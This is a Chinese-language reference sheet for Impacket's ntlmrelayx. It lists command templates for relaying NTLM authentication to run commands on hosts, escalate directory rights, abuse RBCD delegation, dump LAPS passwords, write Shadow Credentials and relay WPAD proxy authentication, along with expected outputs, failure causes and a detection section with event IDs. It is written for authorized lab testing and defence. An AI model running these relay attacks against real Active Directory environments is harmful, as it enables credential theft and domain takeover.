# ntlmrelayx 用法（R-IDN-09）

- 服务：NTLM 认证中继（SMB、LDAP/LDAPS、HTTP、MSSQL、RPC 等目标协议） ｜ 端口：入站 445/139/80/8080，出站 445/389/636/1433/80 ｜ 动作：建立中继监听、按目标列表转发认证、导出哈希/执行授权命令、启动 SOCKS 会话 ｜ 工具：`impacket-ntlmrelayx`、`Responder`（触发认证） ｜ 适用系统与版本：Kali GNU/Linux Rolling（Impacket 0.13.1） ｜ 前提：仅限明确授权的 AD 靶场；目标未启用 SMB 签名、LDAP 签名/通道绑定允许中继；已配置触发源与目标列表；中继成功不等于提权或接管 ｜ 占位符：`<TARGETS_FILE>`、`<TARGET_IP>`、`<COMMAND>`、`<HASH_FILE>`、`<LOOT_DIR>`、`<DC_IP>`、`<TARGET_USER>`、`<SOCKS_PORT>`、`<TARGET_ACCOUNT>`、`<CERT_PATH>`、`<WPAD_HOST>`、`<AUTH_NUM>` ｜ 证据状态：文档核对

## 建立中继与捕获哈希

`impacket-ntlmrelayx -tf <TARGETS_FILE> -smb2support -of <HASH_FILE> -l <LOOT_DIR>`
条件：已准备仅包含授权目标的 `<TARGETS_FILE>`，并确认目标 SMB 签名未强制要求时使用。
作用：从目标列表读取中继目标，以 SMB2 支持接收中继连接，将捕获的哈希写入 `<HASH_FILE>` 相关文件并把 loot 保存到 `<LOOT_DIR>`；目标列表每行一个主机或完整 URL。

`impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -c <COMMAND>`
条件：明确授权在目标上执行验证命令，且目标允许匿名/中继管理员权限时使用。
作用：将认证中继到单个 SMB 目标并执行 `<COMMAND>` 以验证中继影响；先在实验账户和一次性靶机验证，不要对生产主机执行。

`impacket-ntlmrelayx -t ldaps://<DC_IP> --escalate-user <TARGET_USER>`
条件：已确认目标 LDAP/LDAPS 未强制签名或通道绑定，且授权测试 LDAP 中继提权路径时使用。
作用：向 `<DC_IP>` 的 LDAPS 中继认证，并尝试提升 `<TARGET_USER>` 的目录权限；若签名/通道绑定强制生效，会提前失败且不应绕过限制。

## SOCKS、交互与监听控制

`impacket-ntlmrelayx -tf <TARGETS_FILE> -socks -socks-port <SOCKS_PORT>`
条件：需要观察已中继的认证会话并复用经过认证的 SOCKS 连接时使用。
作用：启动 SOCKS 代理监听 `<SOCKS_PORT>`，成功中继的连接保留为可用会话；实际工具只能连接已成功中继的协议会话，不代表任意目标端口均可访问。

`impacket-ntlmrelayx -tf <TARGETS_FILE> -i`
条件：希望在中继成功后交互式查看 SMB/LDAP/SQL 会话时使用。
作用：开启本地交互式控制台；中继类型决定可用的交互命令，不能把所有协议都当成 shell。

`impacket-ntlmrelayx -t smb://<TARGET_IP> --no-http-server --no-smb-server`
条件：只测试特定协议目标、需要关闭多余中继监听服务以减少暴露面时使用。
作用：关闭 HTTP 与 SMB 内建监听，只保留显式目标所需的出站中继；实际开关应按帮助列表选择，避免误关闭接收伪造认证所需的服务器。

## 目录写、LAPS、Shadow Credentials 与 WPAD（R-KALI-173 补写）

`impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access --no-smb-server`
条件：中继到的账号必须是计算机账号（用户名以 `$` 结尾），目标 LDAP/LDAPS 未强制签名/通道绑定；不指定 `--escalate-user` 时，工具会在 `CN=Computers` 下新建随机计算机账号作为被授权方，要求 MachineAccountQuota 允许加机器且 LDAP 走 TLS/StartTLS。
作用：在 `ldapattack.py` 中仅当 `self.username[-1] == '$'` 才触发 `delegateAttack`，定位被中继计算机对象并读写 `msDS-AllowedToActOnBehalfOfOtherIdentity`；自动加机器时打印新增计算机的用户名与随机口令（`Adding new computer with username: ... and password: ...`），成功后打印 `Delegation rights modified succesfully!` 与 `... can now impersonate users on ... via S4U2Proxy`，后续用 S4U2Proxy（如 `getST`）完成利用。
`impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access --escalate-user <TARGET_USER> --no-smb-server`
条件：希望把 RBCD 权限授予已有授权测试账号时使用；`<TARGET_USER>` 必须在域内存在，或配 `--sid` 直接传 SID。
作用：用 `<TARGET_USER>` 的 SID 写入 ACE；账号不存在时打印 `User to escalate does not exist!`，被中继计算机对象找不到时打印 `Computer to modify does not exist! (wrong domain?)`，权限不足报 `insufficient rights`；中继的若不是计算机账号则整个分支不执行。
`impacket-ntlmrelayx -t ldaps://<DC_IP> --dump-laps --no-smb-server`
条件：中继账号对目标计算机的旧版 LAPS 属性有读取权限时使用；只覆盖旧版 LAPS。
作用：在域根搜索 `(&(objectCategory=computer))`，读取 `ms-MCS-AdmPwd`，把 `DN:...` 与 `Password:...` 逐行追加到当前目录的 `laps-dump-<中继账号>-<随机数>` 文件；成功打印 `Successfully dumped N LAPS passwords through relayed account <user>`，无可读项打印 `The relayed user ... does not have permissions to read any LAPS passwords`。不读取 Windows LAPS 的 `msLAPS-Password`/`msLAPS-EncryptedPassword`。
`impacket-ntlmrelayx -t ldaps://<DC_IP> --shadow-credentials --no-smb-server`
条件：未指定 `--shadow-target` 时默认以被中继账号本身为目标，且目标对象存在 `msDS-KeyCredentialLink` 属性时使用。
作用：生成自签名证书，把新密钥凭据写入目标 `msDS-KeyCredentialLink`（输出 `Updating the msDS-KeyCredentialLink attribute of ...` 与 `Updated the msDS-KeyCredentialLink attribute of the target object`），并导出 PFX（默认）或 PEM，打印类似 `python3 PKINITtools/gettgtpkinit.py -cert-pfx ... DOMAIN/target file.ccache` 的后续提示；属性不存在时打印 `Attribute msDS-KeyCredentialLink does not exist`。
`impacket-ntlmrelayx -t ldaps://<DC_IP> --shadow-credentials --shadow-target <TARGET_ACCOUNT> --export-type PEM --cert-outfile-path <CERT_PATH> --no-smb-server`
条件：需要为其他用户或计算机账号（`user` 或 `computer$`）写入 KeyCredential 并导出证书文件时使用；目标需具备写入 `msDS-KeyCredentialLink` 的权限。
作用：`--shadow-target` 指定目标账号，`--export-type PEM` 导出 PEM 证书与私钥（导出 PEM 时不需要 PFX 口令），`--cert-outfile-path` 指定输出路径前缀；默认 PFX 时可用 `--pfx-password` 设置 PFX 口令，并提示 `gettgtpkinit.py -cert-pfx ... -pfx-pass ...`。
`impacket-ntlmrelayx -t ldaps://<DC_IP> -wh <WPAD_HOST> -wa <AUTH_NUM> --no-smb-server`
条件：授权测试 Proxy Authentication 攻击，HTTP 服务器保持开启（不要加 `--no-http-server`）、`wpad` 域名解析到中继主机且目标客户端会请求 `http://wpad/wpad.dat` 时使用；`-wh` 设置的 `<WPAD_HOST>` 会写入 PAC 文件中的代理地址。
作用：客户端请求 `/wpad.dat` 时返回 `application/x-ns-proxy-autoconfig` 的 PAC（`PROXY <WPAD_HOST>`），客户端随后以 NTLM 向代理认证，ntlmrelayx 再把代理认证中继到 `-t`/`-tf` 指定的目标；`-wa` 控制同一客户端在返回 PAC 前先经历多少次认证提示（默认 1；`0` 立即返回），日志出现 `(HTTP): Serving PAC file to client ...`；未设 `-wh` 时不启用 WPAD 响应。

## 预期输出与失败分支

- `SMB signing is required on target` 或中继后认证失败：目标强制 SMB 签名，LanmanServer 默认策略不允许中继；这是目标防护生效，不是命令错误。
- LDAP 中继报 `LDAP signing is required`、`channel binding` 或权限错误：确认目标 LDAP 签名/通道绑定与账号权限；不要将失败解释为目录可被接管。
- 启动时报端口占用：默认 445/139/80 已被 Responder 或系统服务占用；关闭冲突服务或使用 `--no-smb-server` 等选项，但保持触发认证所需的监听链路。
- 目标列表无连接：检查 `<TARGETS_FILE>` 的 URL 格式、DNS/端口、网络可达性和触发源是否发送认证；先看 `-debug` 输出。
- 中继成功但没有命令执行或哈希导出：中继账号可能不是目标本地管理员，或目标协议不允许该操作；应以具体输出和权限模型判断影响。
- `--delegate-access` 只在中继到计算机账号（`$` 结尾）时触发；不带 `--escalate-user` 会自动加机器，`ldap://` 会尝试 StartTLS 升级，TLS 失败、MachineAccountQuota 为 0 或权限不足时报 `Failed to add a new computer...`，此时改用 `--escalate-user <TARGET_USER>` 指定已有账号。
- `--dump-laps` 只读取旧版 `ms-MCS-AdmPwd`，对仅部署 Windows LAPS（`msLAPS-Password`/`msLAPS-EncryptedPassword`）的目标会得到 `does not have permissions to read any LAPS passwords` 或空结果；命中后密码写入当前目录的 `laps-dump-*` 文件（默认不在终端打印，仅在 `-debug` 下输出），测试后按敏感凭据清理。
- `--shadow-credentials` 未给 `--shadow-target` 时以被中继账号为目标，想写其他账号必须显式指定；目标缺少 `msDS-KeyCredentialLink` 或权限不足会失败，导出 PFX 默认带随机口令，后续仍需 `gettgtpkinit.py` 等 PKINIT 工具与域控证书环境。
- `-wh` 只在收到 `/wpad.dat` 请求且 `-wh` 已设置时返回 PAC；默认 `-wa 1` 下同一客户端第一次请求不会立即拿到 PAC（先触发认证提示），`-wa 0` 才立即返回；未开 HTTP 服务器、`wpad` 未解析到中继主机或客户端禁用自动代理发现时不会触发。

## 对应检测观测

- 目标端：4624/4625 登录事件中的异常源 IP、登录类型与账号组合；SMB 会话和共享访问日志；LDAP 写入/ACL 修改与 5136 事件。
- 域控：LDAP 签名/通道绑定检查、中继来源的 LDAP 绑定失败、`--escalate-user` 引起的权限变化；4662/5136 关联。
- 网络侧：短时间内同一源 IP 向多个目标发起的 SMB/LDAP 认证、异常 SMB2 协商、Responder 触发后的 NTLM 认证流。
- 终端：可疑命令执行、服务/计划任务创建、进程链与 PowerShell 日志；SOCKS/交互会话只应出现在授权靶场。
- 目录写（R-KALI-173 补写）：`--delegate-access` 会修改计算机对象的 `msDS-AllowedToActOnBehalfOfOtherIdentity`，`--shadow-credentials` 会修改 `msDS-KeyCredentialLink`，审计 4662/5136 可看到属性写入；自动加机器会在 `CN=Computers` 产生随机计算机账号，对应 4741（计算机账户创建）与 4742（计算机账户变更）。
- LAPS 读取：中继账号对 `ms-MCS-AdmPwd` 的大范围 LDAP 搜索与读取属性会出现在 4662 及 LDAP 查询日志；中继主机当前目录出现 `laps-dump-*` 文件，命令行含 `--dump-laps`。
- WPAD/代理认证：内网出现 `wpad` 名称解析与 `GET /wpad.dat` 请求、返回 `application/x-ns-proxy-autoconfig` 的 PAC、随后 407 `Proxy-Authenticate: NTLM` 认证；HTTP 服务器日志有 `(HTTP): Serving PAC file to client`，与 DNS/代理日志关联。ATT&CK 对应 T1557.001（Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay）与 T1098（Account Manipulation）。

## 来源与许可

- Impacket 0.13.1 的 `ntlmrelayx.py -h` 输出与公开使用说明；NTLM 中继前提参考 Microsoft 的 SMB 签名、LDAP 签名与 LDAP 通道绑定文档；Impacket 许可按上游仓库执行。本文仅限授权靶场使用。
- R-KALI-173 补写（`文档核对`，未连接真实 AD）：依据 Kali `python3-impacket 0.13.1-1`（deb SHA-256 `7a3b9e8db1b3d61b7204d8ffa395ceb8e796cb77fa5358570bdf58dfa9924cde`）包内 `ntlmrelayx.py`、`ntlmrelayx/attacks/ldapattack.py`、`ntlmrelayx/servers/httprelayserver.py`，核对 `--delegate-access`（仅 `$` 计算机账号、自动加机器的随机账号/口令与 TLS 要求）、`--escalate-user`/`--sid`、`--dump-laps`（只读 `ms-MCS-AdmPwd`、输出 `laps-dump-*` 文件）、`--shadow-credentials`（默认目标为中继账号、`msDS-KeyCredentialLink` 写入、PEM/PFX 导出与 `gettgtpkinit.py` 提示）、`-wh`/`-wa`（`/wpad.dat` PAC 与按客户端计数的认证提示阈值）；原段落未改动。
